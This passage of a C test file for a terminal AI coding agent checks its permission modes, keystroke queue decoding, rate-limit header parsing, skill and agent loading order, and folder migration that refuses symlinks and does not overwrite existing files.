    CHECK(strstr(out.data, "plan mode") != NULL); CHECK(!is_file("p.txt")); sb_clear(&out);
    a = cJSON_CreateObject(); cJSON_AddStringToObject(a, "path", ".");
    CHECK(tools_execute("list_dir", a, &out) == TOOL_OK); cJSON_Delete(a); sb_clear(&out);

    /* accept-edits: file writes go through, shell still needs confirmation */
    g_cfg.mode = MODE_ACCEPT_EDITS;
    a = cJSON_CreateObject(); cJSON_AddStringToObject(a, "path", "p.txt"); cJSON_AddStringToObject(a, "content", "hello\n");
    CHECK(tools_execute("write_file", a, &out) == TOOL_OK); cJSON_Delete(a); CHECK(is_file("p.txt")); sb_clear(&out);
    a = cJSON_CreateObject(); cJSON_AddStringToObject(a, "path", "p.txt"); cJSON_AddStringToObject(a, "old_string", "hello"); cJSON_AddStringToObject(a, "new_string", "bye");
    CHECK(tools_execute("edit_file", a, &out) == TOOL_OK); cJSON_Delete(a); sb_clear(&out);
    a = cJSON_CreateObject(); cJSON_AddStringToObject(a, "command", "echo hi");
    CHECK(tools_execute("bash", a, &out) == TOOL_DENIED); cJSON_Delete(a); sb_clear(&out);

    /* auto: everything runs */
    g_cfg.mode = MODE_AUTO;
    a = cJSON_CreateObject(); cJSON_AddStringToObject(a, "command", "echo hi");
    CHECK(tools_execute("bash", a, &out) == TOOL_OK); cJSON_Delete(a); CHECK(strstr(out.data, "hi") != NULL); sb_clear(&out);

    /* names round-trip */
    CHECK(mode_parse("plan") == MODE_PLAN); CHECK(mode_parse("accept-edits") == MODE_ACCEPT_EDITS);
    CHECK(mode_parse("yolo") == MODE_AUTO); CHECK(mode_parse("nope") == -1);
    for (int m = 0; m < MODE_COUNT; m++) CHECK(mode_parse(mode_name(m)) == m);

    sb_free(&out); g_cfg.mode = MODE_MANUAL;
    CHECK(chdir(old) == 0);
    char cmd[400]; snprintf(cmd, sizeof cmd, "rm -rf '%s'", dir); if (system(cmd)) {}
}
static void test_modes(void) { char *o = capture(test_modes_body, NULL); free(o); }

/* ---------- message queue: keystrokes typed while busy -> text ---------- */
static void test_queue(void) {
    #define KT(str) term_keys_to_text((const unsigned char *)(str), sizeof(str) - 1, NULL)
    #define KTC(str, cc) term_keys_to_text((const unsigned char *)(str), sizeof(str) - 1, &(cc))
    char *t;
    t = KT("hello world"); CHECK_STR(t, "hello world"); free(t);
    t = KT("  padded  \n"); CHECK_STR(t, "padded"); free(t);
    t = KT("helo\x7flo"); CHECK_STR(t, "hello"); free(t);                       /* backspace */
    t = KT("caf\xc3\xa9\x7f!"); CHECK_STR(t, "caf!"); free(t);               /* backspace removes a whole UTF-8 char */
    t = KT("wrong\x15right"); CHECK_STR(t, "right"); free(t);                  /* Ctrl-U */
    t = KT("keep this bad\x17good"); CHECK_STR(t, "keep this good"); free(t);  /* Ctrl-W */
    t = KT("a\x1b[Db\x1b[1;5Cc\x1bOAd"); CHECK_STR(t, "bacd"); free(t);      /* Left and Right move the caret, Up is dropped */
    /* the caret: edits go where it is, and the caret's offset is reported with the text */
    { size_t cc = 0; t = KTC("hello wrld\x1b[D\x1b[D\x1b[D" "o", cc);   /* insert before the caret */
      CHECK_STR(t, "hello world"); CHECK(cc == 8); free(t); }
    t = KT("abc\x1b[Hx"); CHECK_STR(t, "xabc"); free(t);                          /* Home: the line's start */
    t = KT("abc\x1bOHx\x1bOFy"); CHECK_STR(t, "xabcy"); free(t);                  /* SS3 Home and End */
    t = KT("abcd\x1b[D\x7f"); CHECK_STR(t, "abd"); free(t);                       /* backspace before the caret */
    t = KT("abcd\x1b[D\x1b[D\x1b[3~"); CHECK_STR(t, "abd"); free(t);             /* Delete after the caret */
    t = KT("one two three\x1b[D\x1b[D\x1b[D\x1b[D\x1b[D\x1b[D\x17"); CHECK_STR(t, "one  three"); free(t);   /* Ctrl-W before the caret */
    t = KT("ab\x1b[D\r"); CHECK_STR(t, "a\nb"); free(t);                          /* a line break at the caret */
    t = KT("\x1b[D" "x\x1b[C"); CHECK_STR(t, "x"); free(t);                       /* moving left of the start stays there */
    { size_t cc = 0; t = KTC("  xy\x1b[D", cc);                              /* trimmed: the caret moves with the trim */
      CHECK_STR(t, "xy"); CHECK(cc == 1); free(t); }
    t = KT("line1\x1b\rline2\nline3"); CHECK_STR(t, "line1\nline2\nline3"); free(t);   /* Alt+Enter, Ctrl-J */
    t = KT("\x1b[200~pasted\r\nlines\x1b[201~"); CHECK_STR(t, "pasted\nlines"); free(t);   /* paste brackets */
    /* a paste while the model works is text, as the ANSI reader makes it: DEL, escape sequences and a second start do not act as keys */
    t = KT("\x1b[200~a\x7f" "b\x1b[201~"); CHECK_STR(t, "ab"); free(t);              /* DEL is not a backspace */
    t = KT("\x1b[200~ab\x1b[Dc\x1b[201~"); CHECK_STR(t, "ab[Dc"); free(t);          /* a left arrow in the paste is text */
    t = KT("\x1b[200~ab\x1b[201~\x1b[Dc"); CHECK_STR(t, "acb"); free(t);            /* a left arrow after the paste moves the caret */
    t = KT("x\x1b[200~y\x1b[201~\x7f"); CHECK_STR(t, "x"); free(t);                  /* a real backspace after the paste */
    t = KT("\x1b[200~a\r\nb\rc\x1b[201~"); CHECK_STR(t, "a\nb\nc"); free(t);       /* CRLF and CR are line breaks */
    t = KT("\x1b[200~a\tb\x1b[201~"); CHECK_STR(t, "a\tb"); free(t);                 /* tab stays */
    t = KT("\x1b[200~\x07\x1bxy\x00z\x1b[201~"); CHECK_STR(t, "xyz"); free(t);     /* controls and ESC go, the letters stay */
    t = KT("\x1b[200~日本 🙂\x1b[201~"); CHECK_STR(t, "日本 🙂"); free(t);             /* UTF-8 */
    t = KT("\x1b[200~a\xff" "b\x1b[201~"); CHECK_STR(t, "a\xef\xbf\xbd" "b"); free(t);   /* a bad byte is U+FFFD, as in the editor */
    t = KT("\x1b[200~ \n \x1b[201~"); CHECK_STR(t, ""); free(t);                   /* only whitespace: nothing */
    t = KT("\x1b[200~abc"); CHECK_STR(t, "abc"); free(t);                           /* unfinished: to the end */
    t = KT("\x1b[200~a\x1b[201~b\x1b[201~"); CHECK_STR(t, "ab"); free(t);          /* a stray end marker is dropped */
    t = KT("\x1b" "fskip"); CHECK_STR(t, "skip"); free(t);                        /* Alt+f with the caret at the end: nothing to the right */
    /* the editor's own keys, so the preview and the replay agree: Ctrl-A/E/B/F, Ctrl-D, Ctrl-K, Alt+b/f, Alt+Backspace, Ctrl+arrows */
    t = KT("abc\x01x\x05y"); CHECK_STR(t, "xabcy"); free(t);                    /* Ctrl-A line start, Ctrl-E line end */
    t = KT("abcd\x02\x02x\x06y"); CHECK_STR(t, "abxcyd"); free(t);             /* Ctrl-B, Ctrl-F */
    t = KT("abcd\x02\x04"); CHECK_STR(t, "abc"); free(t);                       /* Ctrl-D deletes after the caret */
    t = KT("abcd\x02\x02\x0b"); CHECK_STR(t, "ab"); free(t);                  /* Ctrl-K deletes to the end of the line */
    t = KT("ab cd\x02\x02\x15"); CHECK_STR(t, "cd"); free(t);                  /* Ctrl-U deletes from the start to the caret */
    t = KT("one two three\x1b" "bX"); CHECK_STR(t, "one two Xthree"); free(t);      /* Alt+b: the caret goes to the word's start */
    t = KT("one two\x1b\x7f"); CHECK_STR(t, "one"); free(t);                    /* Alt+Backspace: the word before the caret */
    t = KT("one two\x1b[1;5D\x1b[1;5DX"); CHECK_STR(t, "Xone two"); free(t);     /* Ctrl+Left twice: back past two words */
    t = KT("one two\x1b[1;5D\x1b[1;5C!"); CHECK_STR(t, "one two!"); free(t);     /* Ctrl+Right: forward to the end */
    t = KT("   \n  "); CHECK_STR(t, ""); free(t);
    /* queue API */
    term_queue_clear(); CHECK(term_queue_count() == 0 && term_queue_pop() == NULL && term_queue_peek() == NULL);
    term_queue_push("one"); term_queue_push(""); term_queue_push("two");
    CHECK(term_queue_count() == 2); CHECK_STR(term_queue_peek(), "one");
    t = term_queue_pop(); CHECK_STR(t, "one"); free(t);
    t = term_queue_pop(); CHECK_STR(t, "two"); free(t);
    CHECK(term_queue_count() == 0);
    /* a queued /command or !line waits for the REPL, but does not hold back the messages
       behind it: those are what the model is waiting for */
    term_queue_push("/save f.md"); term_queue_push("behind it"); term_queue_push("!ls");
    t = term_queue_pop_plain(); CHECK_STR(t, "behind it"); free(t);
    CHECK(term_queue_count() == 2 && term_queue_pop_plain() == NULL);
    CHECK_STR(term_queue_peek(), "/save f.md");
    /* a queued message waits; it is only taken out, never acted on in flight */
    term_queue_clear();
    term_queue_push("look at this too"); CHECK(term_queue_count() == 1);
    t = term_queue_pop_plain(); CHECK_STR(t, "look at this too"); free(t);
    CHECK(term_queue_count() == 0);
    #undef KT
    /* a wrapped row continues in the colours its line opened: the repaint re-sends them (term_sgr_track) */
    { sbuf st; sb_init(&st);
      term_sgr_track(&st, "\x1b[2mone two\x1b[0m", strlen("\x1b[2mone two\x1b[0m")); CHECK(st.len == 0);
      term_sgr_track(&st, "\x1b[2mfirst", strlen("\x1b[2mfirst")); CHECK_STR(st.data, "\x1b[2m");
      term_sgr_track(&st, "\x1b[38;5;132mx\x1b[m", strlen("\x1b[38;5;132mx\x1b[m")); CHECK(st.len == 0);
      term_sgr_track(&st, "\x1b[1m\x1b[32mok", strlen("\x1b[1m\x1b[32mok")); CHECK_STR(st.data, "\x1b[1m\x1b[32m");
      sb_free(&st); }
    /* the rate limits of a response: its anthropic-ratelimit-* headers, per model (util.c) */
    { ratelimit_info rl; memset(&rl, 0, sizeof rl);
      const char *h1 = "anthropic-ratelimit-input-tokens-remaining: 1999000\r\n";
      ratelimit_header(&rl, h1, strlen(h1)); CHECK(rl.have && rl.in_rem == 1999000 && rl.in_lim == 0);
      const char *h2 = "Anthropic-RateLimit-Requests-Limit:  1000 \r\n";
      ratelimit_header(&rl, h2, strlen(h2)); CHECK(rl.req_lim == 1000);
      const char *h3 = "anthropic-ratelimit-output-tokens-limit: 400000\r\n";
      ratelimit_header(&rl, h3, strlen(h3)); CHECK(rl.out_lim == 400000);
      const char *h4 = "anthropic-ratelimit-input-tokens-reset: 2026-10-15T10:00:00Z\r\n";
      ratelimit_header(&rl, h4, strlen(h4)); CHECK_STR(rl.reset, "2026-10-15T10:00:00Z");
      const char *h5 = "anthropic-ratelimit-tokens-remaining: 5\r\n";   /* the aggregate is not one of the three */
      ratelimit_header(&rl, h5, strlen(h5)); CHECK(rl.in_rem == 1999000);
      const char *h6 = "content-type: application/json\r\n";
      ratelimit_header(&rl, h6, strlen(h6)); CHECK(rl.out_rem == 0);
      const char *h7 = "anthropic-ratelimit-requests-remaining: many\r\n";   /* not a number: ignored */
      ratelimit_header(&rl, h7, strlen(h7)); CHECK(rl.req_rem == 0);
      ratelimit_info none; memset(&none, 0, sizeof none);
      ratelimit_set("claude-test-a", &none); CHECK(!ratelimit_get("claude-test-a", &rl));   /* nothing to keep */
      ratelimit_set("claude-test-a", &rl); ratelimit_info back; CHECK(ratelimit_get("claude-test-a", &back) && back.in_rem == 1999000);
      CHECK(!ratelimit_get("claude-test-b", &back)); }
    /* prompt history keeps the latest 100 queries */
    for (int i = 0; i < 150; i++) { char l[32]; snprintf(l, sizeof l, "query %d", i); hist_add(l); }
    CHECK(hist_count() == 100);
    CHECK_STR(hist_get(0), "query 50"); CHECK_STR(hist_get(99), "query 149"); CHECK(hist_get(100) == NULL);
    hist_add("query 149"); CHECK(hist_count() == 100);   /* consecutive duplicates collapse */
}

/* ---------- skills ---------- */
/* the skills this test made: the bundled ones (the checkout's skills/, which the build reads) are left out */
static int skills_load_unbundled(void) {
    int n = 0;
    skills_load();
    for (int i = 0; i < skills_count(); i++) if (strcmp(skill_get(i)->source, "bundled")) n++;
    return n;
}

#define P(rel) (snprintf(pb, sizeof pb, "%s/" rel, hm), pb)   /* a path under the test's fake HOME (needs hm and pb) */
static void test_skills(void) {
    char dir[] = "/tmp/crowtest_s_XXXXXX"; CHECK(mkdtemp(dir) != NULL);
    char old[4096]; CHECK(getcwd(old, sizeof old) != NULL); CHECK(chdir(dir) == 0);
    setenv("XDG_CONFIG_HOME", dir, 1);   /* keep user skills out of the picture */
    CHECK(skills_load_unbundled() == 0);   /* the checkout's own skills/ are bundled: counted apart */
    CHECK(mkdir_p(".corbienest/skills/rev") == 0);
    const char *body = "---\nname: rev\ndescription: \"Review things\"\n---\n\nReview: $ARGUMENTS\nEnd.\n";
    CHECK(write_whole_file(".corbienest/skills/rev/SKILL.md", body, strlen(body)) == 0);
    const char *flat = "No frontmatter here.\n";
    CHECK(write_whole_file(".corbienest/skills/plain.md", flat, strlen(flat)) == 0);
    CHECK(mkdir_p(".corbienest/skills/tester") == 0);   /* a role: its frontmatter names a model */
    const char *role = "---\nname: tester\ndescription: Writes the tests\nmodel: qwen3-coder:30b\n---\nWrite the tests.\n";
    CHECK(write_whole_file(".corbienest/skills/tester/SKILL.md", role, strlen(role)) == 0);
    CHECK(skills_load_unbundled() == 3);
    const skill_t *s = skill_find("/rev"); CHECK(s != NULL);
    if (s) CHECK(s->model == NULL);   /* no model: inherit the one in use */
    s = skill_find("tester"); CHECK(s != NULL);
    if (s) { CHECK_STR(s->model, "qwen3-coder:30b"); CHECK_STR(s->body, "Write the tests.\n"); }
    s = skill_find("/rev"); CHECK(s != NULL);
    if (s) {
        CHECK_STR(s->desc, "Review things"); CHECK_STR(s->body, "Review: $ARGUMENTS\nEnd.\n"); CHECK_STR(s->source, "project");
        char *e = skill_expand(s, "a.c b.c");
        CHECK(strstr(e, "Review: a.c b.c\nEnd.") != NULL); CHECK(strstr(e, "<skill name=\"rev\"") != NULL); CHECK(!strstr(e, "Arguments:"));
        free(e);
    }
    s = skill_find("plain"); CHECK(s != NULL);
    if (s) {
        CHECK_STR(s->body, flat);
        char *e = skill_expand(s, "x"); CHECK(strstr(e, "Arguments: x") != NULL); free(e);   /* no $ARGUMENTS: appended */
    }
    CHECK(skill_find("missing") == NULL);
    char path[512]; CHECK(skill_scaffold("new-one", path, sizeof path) == 0); CHECK(is_file(path));
    CHECK(skill_scaffold("new-one", path, sizeof path) == 1);
    CHECK(skill_scaffold("bad name!", path, sizeof path) == -1);
    CHECK(skills_load_unbundled() == 4);   /* rev, plain, tester and the scaffolded one */
    char *sec = skills_prompt_section(); CHECK(sec && strstr(sec, "/new-one") && strstr(sec, "written in C")); free(sec);
    /* Claude Code's own ~/.claude/skills and ~/.claude/agents are read, last (the Claude app's skills in synced/ add nothing): ours of the same name win, and the Claude
     * app's synced/ folder (skills one level further down) adds nothing */
    {
        char *oh = getenv("HOME") ? xstrdup(getenv("HOME")) : NULL;
        char hm[600], pb[700]; snprintf(hm, sizeof hm, "%s/home", dir);   /* not the project: ./.claude is read as the project's */
        setenv("HOME", hm, 1);
        CHECK(mkdir_p(P(".claude/skills/ccskill")) == 0 && mkdir_p(P(".claude/skills/rev")) == 0 && mkdir_p(P(".claude/skills/synced/u1/appskill")) == 0);
        const char *cc = "---\nname: ccskill\ndescription: From Claude Code\n---\nCC body.\n";
        CHECK(write_whole_file(P(".claude/skills/ccskill/SKILL.md"), cc, strlen(cc)) == 0);
        const char *shadow = "---\nname: rev\ndescription: Claude's rev\n---\nNot this one.\n";
        CHECK(write_whole_file(P(".claude/skills/rev/SKILL.md"), shadow, strlen(shadow)) == 0);
        const char *app = "---\nname: appskill\ndescription: A Claude app skill\n---\nx\n";
        CHECK(write_whole_file(P(".claude/skills/synced/u1/appskill/SKILL.md"), app, strlen(app)) == 0);
        /* the Agent Skills standard's cross-client folders: ./.agents/skills and ~/.agents/skills, between our own and Claude Code's */
        CHECK(mkdir_p(".agents/skills/proj-agents") == 0 && mkdir_p(".agents/skills/rev") == 0 && mkdir_p(P(".agents/skills/home-agents")) == 0 && mkdir_p(P(".agents/skills/ccskill")) == 0);
        const char *pa = "---\nname: proj-agents\ndescription: From ./.agents/skills\n---\nP.\n";
        const char *ra = "---\nname: rev\ndescription: The .agents rev\n---\nNot this one either.\n";
        const char *ha = "---\nname: home-agents\ndescription: From ~/.agents/skills\n---\nH.\n";
        const char *ca = "---\nname: ccskill\ndescription: The ~/.agents ccskill\n---\nBefore Claude Code's.\n";
        CHECK(write_whole_file(".agents/skills/proj-agents/SKILL.md", pa, strlen(pa)) == 0);
        CHECK(write_whole_file(".agents/skills/rev/SKILL.md", ra, strlen(ra)) == 0);
        CHECK(write_whole_file(P(".agents/skills/home-agents/SKILL.md"), ha, strlen(ha)) == 0);
        CHECK(write_whole_file(P(".agents/skills/ccskill/SKILL.md"), ca, strlen(ca)) == 0);
        CHECK(skills_load_unbundled() == 7);   /* the four, ccskill, proj-agents and home-agents */
        s = skill_find("proj-agents"); CHECK(s != NULL);
        if (s) CHECK_STR(s->desc, "From ./.agents/skills");
        s = skill_find("home-agents"); CHECK(s != NULL);
        if (s) CHECK_STR(s->desc, "From ~/.agents/skills");
        s = skill_find("ccskill"); CHECK(s != NULL);
        if (s) CHECK_STR(s->desc, "The ~/.agents ccskill");   /* ~/.agents/skills is read before ~/.claude/skills */
        s = skill_find("rev"); CHECK(s != NULL);
        if (s) CHECK_STR(s->desc, "Review things");   /* .corbienest's: before ./.agents' and both .claude ones */
        CHECK(skill_find("appskill") == NULL);
        CHECK(mkdir_p(P(".claude/agents")) == 0 && mkdir_p(".corbienest/agents") == 0);
        const char *a1 = "---\nname: cc-only-agent\ndescription: From ~/.claude/agents\ntools: Read\n---\nRole.\n";
        const char *a2 = "---\nname: cc-shared-agent\ndescription: Claude's copy\n---\nOld.\n";
        const char *a3 = "---\nname: cc-shared-agent\ndescription: Ours\n---\nNew.\n";
        CHECK(write_whole_file(P(".claude/agents/cc-only-agent.md"), a1, strlen(a1)) == 0);
        CHECK(write_whole_file(P(".claude/agents/cc-shared-agent.md"), a2, strlen(a2)) == 0);
        CHECK(write_whole_file(".corbienest/agents/cc-shared-agent.md", a3, strlen(a3)) == 0);
        agents_load();
        const agent_t *ag = agent_find("cc-only-agent"); CHECK(ag != NULL);
        if (ag) CHECK_STR(ag->description, "From ~/.claude/agents");
        ag = agent_find("cc-shared-agent"); CHECK(ag != NULL);
        if (ag) CHECK_STR(ag->description, "Ours");   /* the project's own file wins over both .claude ones */
        /* .agents/agents (project) and ~/.agents/agents (user): after .corbienest, before .claude; the user's before ~/.claude */
        CHECK(mkdir_p(".agents/agents") == 0 && mkdir_p(P(".agents/agents")) == 0);
        const char *b1 = "---\nname: dot-agents-proj\ndescription: From ./.agents/agents\n---\nR.\n";
        const char *b2 = "---\nname: cc-shared-agent\ndescription: The .agents copy\n---\nNot this.\n";
        const char *b3 = "---\nname: cc-only-agent\ndescription: From ~/.agents/agents\n---\nR.\n";
        CHECK(write_whole_file(".agents/agents/dot-agents-proj.md", b1, strlen(b1)) == 0);
        CHECK(write_whole_file(".agents/agents/cc-shared-agent.md", b2, strlen(b2)) == 0);
        CHECK(write_whole_file(P(".agents/agents/cc-only-agent.md"), b3, strlen(b3)) == 0);
        agents_load();
        ag = agent_find("dot-agents-proj"); CHECK(ag != NULL);
        if (ag) CHECK_STR(ag->description, "From ./.agents/agents");
        ag = agent_find("cc-shared-agent"); CHECK(ag != NULL);
        if (ag) CHECK_STR(ag->description, "Ours");   /* .corbienest's file before .agents' */
        ag = agent_find("cc-only-agent"); CHECK(ag != NULL);
        if (ag) CHECK_STR(ag->description, "From ~/.agents/agents");   /* ~/.agents/agents before ~/.claude/agents */
        /* skills: a comma list in the agent file; the task's own argument as a string or an array */
        const char *c1 = "---\nname: skilled-agent\ndescription: Has skills\nskills: alpha, beta\n---\nR.\n";
        CHECK(write_whole_file(".corbienest/agents/skilled-agent.md", c1, strlen(c1)) == 0);
        agents_load();
        ag = agent_find("skilled-agent"); CHECK(ag != NULL);
        if (ag) CHECK_STR(ag->skills, "alpha, beta");
        ag = agent_find("cc-shared-agent"); CHECK(ag != NULL && ag->skills == NULL);
        /* isolation: the agent file's key (worktree: it writes, in a copy); Claude Code's Write/Edit/MultiEdit are ours */
        const char *c2 = "---\nname: writer-agent\ndescription: Writes in a copy\nisolation: worktree\ntools: Read, Write, MultiEdit\n---\nW.\n";
        CHECK(write_whole_file(".corbienest/agents/writer-agent.md", c2, strlen(c2)) == 0);
        agents_load();
        ag = agent_find("writer-agent"); CHECK(ag != NULL);
        if (ag) {
            CHECK_STR(ag->isolation, "worktree");
            CHECK(task_isolation(NULL, ag->isolation) == 1);
            CHECK(agent_allows(ag, "read_file") && agent_allows(ag, "write_file") && agent_allows(ag, "edit_file") && !agent_allows(ag, "bash"));
        }
        ag = agent_find("skilled-agent"); CHECK(ag != NULL && ag->isolation == NULL);
        cJSON *ja = cJSON_Parse("{\"a\":\"x,y\",\"b\":[\"p\",\"\",\"q\"],\"c\":\"\",\"d\":3}");
        char *l = tools_arg_list(ja, "a"); CHECK(l && !strcmp(l, "x,y")); free(l);
        l = tools_arg_list(ja, "b"); CHECK(l && !strcmp(l, "p,q")); free(l);
        CHECK(tools_arg_list(ja, "c") == NULL && tools_arg_list(ja, "d") == NULL && tools_arg_list(ja, "zz") == NULL && tools_arg_list(NULL, "a") == NULL);
        cJSON_Delete(ja);
        if (oh) { setenv("HOME", oh, 1); free(oh); } else unsetenv("HOME");
        agents_load();
    }
    /* moving a folder's entries into another (the .corbienest -> .agents offer): nothing is overwritten, a symlink is never
     * followed, an emptied source goes, one with something left stays */
    {
        CHECK(mkdir_p("mv/src/a-skill") == 0 && mkdir_p("mv/src/b-skill") == 0 && mkdir_p("mv/dst") == 0);
        CHECK(write_whole_file("mv/src/a-skill/SKILL.md", "A\n", 2) == 0 && write_whole_file("mv/src/b-skill/SKILL.md", "B-new\n", 6) == 0);
        CHECK(write_whole_file("mv/src/flat.md", "flat\n", 5) == 0 && write_whole_file("mv/src/.hidden", "h", 1) == 0);
        CHECK(mkdir_p("mv/dst/b-skill") == 0 && write_whole_file("mv/dst/b-skill/SKILL.md", "B-old\n", 6) == 0);   /* a name that is taken there */
        CHECK(dir_entries("mv/src") == 3 && dir_entries("mv/missing") == -1);   /* the hidden one is not counted */
        dir_move_result r = dir_migrate("mv/src", "mv/dst");
        CHECK(!r.refused && r.moved == 2 && r.clashed == 1 && r.failed == 0);
        CHECK_STR(r.names, "b-skill");
        CHECK(is_file("mv/dst/a-skill/SKILL.md") && is_file("mv/dst/flat.md") && !is_file("mv/src/a-skill/SKILL.md"));
        size_t bl; char *bd = read_whole_file("mv/dst/b-skill/SKILL.md", &bl, 100);
        CHECK(bd && !strcmp(bd, "B-old\n")); free(bd);   /* not replaced */
        CHECK(is_file("mv/src/b-skill/SKILL.md") && is_dir("mv/src"));   /* what could not move, and so the folder, stays */
        /* now the clash is gone: a second run moves it, and the emptied source folder is removed (its hidden file keeps it) */
        CHECK(system("rm -rf mv/dst/b-skill") == 0);
        r = dir_migrate("mv/src", "mv/dst");
        CHECK(r.moved == 1 && r.clashed == 0 && is_file("mv/dst/b-skill/SKILL.md") && is_dir("mv/src"));   /* .hidden is still in it */
        CHECK(unlink("mv/src/.hidden") == 0 && dir_migrate("mv/src", "mv/dst").moved == 0 && !is_dir("mv/src"));   /* nothing left to move, and the folder is empty now: gone */
    }
    {   /* a symlinked source or destination is refused: the entries could be taken from, or carried to, somewhere else */
        CHECK(mkdir_p("sl/real") == 0 && mkdir_p("sl/src/x") == 0 && mkdir_p("sl/target") == 0);
        CHECK(symlink("target", "sl/dstlink") == 0 && symlink("src", "sl/srclink") == 0);
        dir_move_result r = dir_migrate("sl/src", "sl/dstlink");
        CHECK(r.refused && r.moved == 0 && is_dir("sl/src/x"));
        r = dir_migrate("sl/src", "sl/dstlink/");
        CHECK(r.refused && r.moved == 0 && is_dir("sl/src/x"));
        r = dir_migrate("sl/srclink", "sl/real");
        CHECK(r.refused && r.moved == 0 && is_dir("sl/src/x") && dir_entries("sl/srclink") == -1);
        r = dir_migrate("sl/srclink/", "sl/real");
        CHECK(r.refused && r.moved == 0 && is_dir("sl/src/x") && dir_entries("sl/srclink/") == -1);
        CHECK(mkdir_p("sl/parent-real") == 0 && symlink("target", "sl/parent-real/agents") == 0);   /* the destination folder itself a symlink */
        r = dir_migrate("sl/src", "sl/parent-real/agents");
        CHECK(r.refused && is_dir("sl/src/x") && !is_dir("sl/target/x"));
        /* symlinked immediate parent directory is refused */
        CHECK(mkdir_p("sl/target/agents") == 0 && symlink("target", "sl/parentlink") == 0);
        r = dir_migrate("sl/src", "sl/parentlink/agents");
        CHECK(r.refused && is_dir("sl/src/x") && !is_dir("sl/target/agents/x"));
        /* symlinked ancestor (like $HOME on NFS) is allowed when missing children are created */
        CHECK(mkdir_p("sl/hsrc/sk") == 0);
        r = dir_migrate("sl/hsrc", "sl/parentlink/newagents/skills");
        CHECK(!r.refused && r.moved == 1 && r.clashed == 0 && r.failed == 0 && is_dir("sl/target/newagents/skills/sk"));
        /* symlinked source entry moves as a symlink without being followed */
        CHECK(mkdir_p("sl/ext") == 0 && write_whole_file("sl/ext/f", "ok", 2) == 0);
        CHECK(mkdir_p("sl/ssrc") == 0 && symlink("../ext", "sl/ssrc/link") == 0);
        r = dir_migrate("sl/ssrc", "sl/sdst");
        struct stat lst;
        CHECK(!r.refused && r.moved == 1 && lstat("sl/sdst/link", &lst) == 0 && S_ISLNK(lst.st_mode) && is_file("sl/ext/f"));
        /* clashing regular file must not be overwritten atomically */
        CHECK(write_whole_file("sl/src/dup.md", "new\n", 4) == 0 && write_whole_file("sl/real/dup.md", "old\n", 4) == 0);
        r = dir_migrate("sl/src", "sl/real");
        CHECK(!r.refused && r.moved == 1 && r.clashed == 1 && r.failed == 0);
        CHECK_STR(r.names, "dup.md");
        size_t dl; char *dd = read_whole_file("sl/real/dup.md", &dl, 100);
        CHECK(dd && !strcmp(dd, "old\n")); free(dd);
        CHECK(is_file("sl/src/dup.md"));
        /* multi-level missing destination is created safely and receives entries */
        CHECK(mkdir_p("sl/msrc/item") == 0);
        r = dir_migrate("sl/msrc", "sl/newparent/sub/dst");
        CHECK(!r.refused && r.moved == 1 && r.clashed == 0 && r.failed == 0 && is_dir("sl/newparent/sub/dst/item"));
    }
    {   /* the pairs the offer asks about: a folder with entries, once; a declined one never again */
        char *oh = getenv("HOME") ? xstrdup(getenv("HOME")) : NULL;
        char hm[600]; snprintf(hm, sizeof hm, "%s/home", dir);
        setenv("HOME", hm, 1);
        CHECK(system("rm -rf .corbienest .agents") == 0 && mkdir_p(".corbienest/skills/p1") == 0 && mkdir_p(".corbienest/agents") == 0);
        CHECK(write_whole_file(".corbienest/agents/ag.md", "x", 1) == 0);
        migrate_pair pr[2]; int np = migrate_pairs(false, pr);
        CHECK(np == 2 && !strcmp(pr[0].kind, "skills") && pr[0].n == 1 && !strcmp(pr[1].kind, "agents") && !strcmp(pr[1].to, ".agents/agents"));
        if (!strncmp(config_dir(), dir, strlen(dir))) {   /* only with the test's own config folder: the decline is written there */
            CHECK(!migrate_declined(pr[0].key));
            migrate_decline(pr[0].key); migrate_decline(pr[0].key);
            CHECK(migrate_declined(pr[0].key) && !migrate_declined(pr[1].key));
            np = migrate_pairs(false, pr);
            CHECK(np == 1 && !strcmp(pr[0].kind, "agents"));
        }
        sbuf hits; sb_init(&hits);
        { const char *mt = "see .corbienest/skills/x/run.sh\nno\n"; CHECK(write_whole_file(".corbienest/agents/ag.md", mt, strlen(mt)) == 0); }
        const char *const needles[] = { "corbienest/skills/", "corbienest/agents/" };
        CHECK(text_mentions(".corbienest/agents", needles, 2, &hits, 5) == 1 && strstr(hits.data, "ag.md:1"));
        sb_free(&hits);
        CHECK(setenv("HOME", dir, 1) == 0);   /* in $HOME the project scope is skipped: its .agents is ~/.agents */
        CHECK(migrate_pairs(false, pr) == 0);
        if (oh) { setenv("HOME", oh, 1); free(oh); } else unsetenv("HOME");
    }
    CHECK(chdir(old) == 0);
    char cmd[400]; snprintf(cmd, sizeof cmd, "rm -rf '%s'", dir); if (system(cmd)) {}
}

/* ---------- finding files for @mentions ---------- */
static const char *match_at(file_match *m, int n, int i) { return i < n ? m[i].path : "(none)"; }
static bool match_has(file_match *m, int n, const char *path) {
    for (int i = 0; i < n; i++) if (!strcmp(m[i].path, path)) return true;
    return false;
}
static void test_files(void) {
    /* which word is a mention: an '@' that starts a word, up to the cursor */
    CHECK(mention_start("look at @src/te", 15) == 9);
    CHECK(mention_start("@", 1) == 1);
    {   /* what the input field colours: the mentions that name something that is there */
        char dir[] = "/tmp/corbie_span_XXXXXX"; CHECK(mkdtemp(dir) != NULL);
        sbuf f, t; sb_init(&f); sb_init(&t); sb_printf(&f, "%s/a.c", dir);
        write_whole_file(f.data, "x", 1);
        sb_printf(&t, "see @%s, and @%s/nope.c or mail@%s @ @%s", f.data, dir, f.data, dir);
        size_t sp[4][2]; int n = mention_spans(t.data, t.len, sp, 4);
        CHECK(n == 2);
        CHECK(sp[0][0] == 4 && sp[0][1] == 5 + f.len);                 /* from the '@', without the comma */
        CHECK(sp[1][1] == t.len && t.data[sp[1][0]] == '@');           /* a directory counts; "mail@…" and a lone '@' do not */
        CHECK(mention_spans(t.data, t.len, sp, 1) == 1 && mention_spans("", 0, sp, 4) == 0);
        remove(f.data); rmdir(dir); sb_free(&f); sb_free(&t);
    }
    CHECK(mention_start("@a b", 4) == -1);                   /* the cursor is in the next word */
    CHECK(mention_start("@a b", 2) == 1);                    /* ... or still in the mention */
    CHECK(mention_start("mail me at a@b.org", 18) == -1);    /* not at the start of a word */
    CHECK(mention_start("no mention", 10) == -1);
    CHECK(mention_start("one\n@two", 8) == 5);               /* a new line starts a word too */

    char dir[] = "/tmp/crowtest_f_XXXXXX"; CHECK(mkdtemp(dir) != NULL);
    char old[4096]; CHECK(getcwd(old, sizeof old) != NULL);
    char proj[64]; snprintf(proj, sizeof proj, "%s/proj", dir);
    CHECK(mkdir_p(proj) == 0); CHECK(chdir(proj) == 0);
